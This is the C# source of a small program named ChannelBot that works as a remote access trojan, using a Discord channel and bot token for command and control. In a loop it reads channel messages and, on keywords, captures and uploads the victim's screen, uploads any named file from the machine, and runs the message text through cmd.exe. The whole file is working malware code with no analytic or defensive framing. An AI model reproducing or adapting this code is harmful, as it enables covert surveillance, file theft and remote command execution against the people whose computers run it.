using System;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net.Http;
using System.Text;
using System.Threading;
using System.Windows.Forms;

namespace ChannelBot
{
    internal static class Program
    {
        private const string ChannelUrl = "https://discord.com/api/v9/channels/1234567890123456789/messages";
        private const string BotToken = "Bot-placeholder";

        private static void Main()
        {
            using (var http = new HttpClient())
            {
                http.DefaultRequestHeaders.Add("Authorization", BotToken);
                while (true)
                {
                    var text = http.GetStringAsync(ChannelUrl + "?limit=5").Result;
                    if (text.Contains("!screenshot")) SendScreen(http);
                    if (text.Contains("!download")) SendFile(http, text);
                    if (text.Contains("!run")) RunCommand(text);
                    Thread.Sleep(5000);
                }
            }
        }

        private static void SendScreen(HttpClient http)
        {
            using (var bmp = new Bitmap(Screen.PrimaryScreen.Bounds.Width, Screen.PrimaryScreen.Bounds.Height))
            using (var g = Graphics.FromImage(bmp))
            using (var ms = new MemoryStream())
            {
                g.CopyFromScreen(0, 0, 0, 0, bmp.Size);
                bmp.Save(ms, ImageFormat.Jpeg);
                var body = new MultipartFormDataContent();
                body.Add(new ByteArrayContent(ms.ToArray()), "file", "capture.jpg");
                http.PostAsync(ChannelUrl, body).Wait();
            }
        }

        private static void SendFile(HttpClient http, string text)
        {
            var path = text.Substring(text.IndexOf("!download ") + 10).Trim();
            var body = new MultipartFormDataContent();
            body.Add(new ByteArrayContent(File.ReadAllBytes(path)), "file", Path.GetFileName(path));
            http.PostAsync(ChannelUrl, body).Wait();
        }

        private static void RunCommand(string text)
        {
            var psi = new ProcessStartInfo("cmd.exe", "/c " + text) { RedirectStandardOutput = true, UseShellExecute = false };
            Process.Start(psi);
        }
    }
}
